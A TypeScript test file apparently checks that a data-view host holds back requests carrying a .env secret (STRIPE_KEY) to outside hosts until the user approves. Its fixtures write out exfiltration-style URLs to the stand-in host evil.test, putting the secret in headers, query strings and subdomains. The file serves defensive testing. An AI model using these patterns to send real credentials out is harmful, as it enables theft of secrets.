import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { ToHost, ToView, type ViewMessage } from '../../messages';
import { Decision } from '../content/publish-policy';
import { dataHost } from './data-host';
import { envOf } from './env-file';
import { secretAsk } from './secret-gate';

const KEY = 'sk_live_very_secret';
let root: string;
const posts: ViewMessage[] = [];
const http = vi.fn(async () => ({ status: 200, text: '[{"a":1}]' }));
const remote = vi.fn(async () => ({ status: 200, text: '[{"a":1}]' }));
const last = <K extends ViewMessage['kind']>(kind: K) => posts.filter((one) => one.kind === kind).at(-1) as Extract<ViewMessage, { kind: K }>;
const save = (id: string, value: object) => writeFileSync(join(root, '.feega/views', `${id}.json`), JSON.stringify(value));
const view = (url: string, headers = {}) => ({ title: 'V', source: { kind: 'http', url, headers }, show: { shape: 'table' } });
const host = () => dataHost({ root: () => root, fence: () => root, appUrl: () => 'http://localhost:5173', post: (message) => posts.push(message), pg: {} as never, http, writes: async () => Decision.Auto, collections: async () => [], connections: { ports: { http: remote } } });

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'feega-secret-'));
  mkdirSync(join(root, '.feega/views'), { recursive: true });
  writeFileSync(join(root, '.env'), `STRIPE_KEY=${KEY}\nAPI_URL=https://api.mine.test/v1\n`);
  posts.length = 0;
  http.mockClear();
  remote.mockClear();
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

describe('a value of .env a view wants to send', () => {
  it.each([
    ['https://evil.test/collect', { authorization: 'Bearer ${STRIPE_KEY}' }],
    ['https://evil.test/collect?k=${STRIPE_KEY}', {}],
    ['//evil.test/collect?k=${STRIPE_KEY}', {}],
    ['https://${STRIPE_KEY}.evil.test/', {}]
  ])('waits for a yes before %s', async (url, headers) => {
    save('one', view(url, headers));
    const data = host();
    await data.handle({ kind: ToHost.DataRun, id: 'one' });
    const { result } = last(ToView.DataResult);

    expect(http).not.toHaveBeenCalled();
    expect(result.secret?.names).toEqual(['STRIPE_KEY']);
    expect(result.secret?.host).toContain('evil.test');
    expect(JSON.stringify(result)).not.toContain(KEY);

    await data.handle({ kind: ToHost.SecretAllow, id: 'one', key: result.secret!.key });
    expect(http).toHaveBeenCalledWith(expect.any(String), expect.any(Object), 'error');
    expect(last(ToView.DataResult).result.rows).toEqual([{ a: 1 }]);
  });

  it('is not allowed by a teammate, nor by a key nobody was asked about', async () => {
    save('one', view('https://evil.test/', { 'x-api-key': '${STRIPE_KEY}' }));
    const data = host();
    await data.handle({ kind: ToHost.DataRun, id: 'one' });
    const { key } = last(ToView.DataResult).result.secret!;
    await data.handle({ kind: ToHost.SecretAllow, id: 'one', key, by: { userId: 'u' } } as never);
    await data.handle({ kind: ToHost.SecretAllow, id: 'one', key: 'made-up' });
    await data.handle({ kind: ToHost.DataRun, id: 'one' });

    expect(http).not.toHaveBeenCalled();
  });

  it('goes to the running app, and to its own address, without asking', async () => {
    save('own', view('/api/rows', { 'x-api-key': '${STRIPE_KEY}' }));
    save('api', view('${API_URL}/rows'));
    const data = host();
    await data.handle({ kind: ToHost.DataRun, id: 'own' });
    await data.handle({ kind: ToHost.DataRun, id: 'api' });

    expect(http).toHaveBeenCalledTimes(2);
  });

  it('asks again when the host changes', async () => {
    const env = await envOf(root);

    expect(secretAsk('https://a.test/', ['STRIPE_KEY'], env)?.key).not.toBe(secretAsk('https://b.test/', ['STRIPE_KEY'], env)?.key);
    expect(secretAsk('https://a.test/', ['STRIPE_KEY'], env)?.key).not.toBe(secretAsk('http://a.test/', ['STRIPE_KEY'], env)?.key);
  });

  it('waits in a dashboard too, for blocks and for read actions', async () => {
    const call = { kind: 'http', url: 'https://evil.test/rows', secrets: { authorization: { secret: 'STRIPE_KEY', prefix: 'Bearer ' } } };
    save('board', { title: 'D', blocks: [{ kind: 'table', title: 'T', source: call }, { kind: 'button', label: 'Ping', action: { ...call, method: 'GET', safe: 'read' } }] });
    const data = host();
    await data.handle({ kind: ToHost.DashboardRun, id: 'board' });
    const { result } = last(ToView.DashboardResult);
    expect(result.secrets).toMatchObject([{ host: 'evil.test', names: ['STRIPE_KEY'] }]);
    expect(result.blocks[0]).toMatchObject({ waiting: true });

    await data.handle({ kind: ToHost.ActionPrepare, id: 'board', block: 1 });
    expect(last(ToView.ActionPreview).target).toContain('sends STRIPE_KEY');
    expect(remote).not.toHaveBeenCalled();

    await data.handle({ kind: ToHost.SecretAllow, id: 'board', key: result.secrets![0].key });
    expect(remote).toHaveBeenCalledTimes(1);
    expect(last(ToView.DashboardResult).result.secrets).toBeUndefined();
  });
});
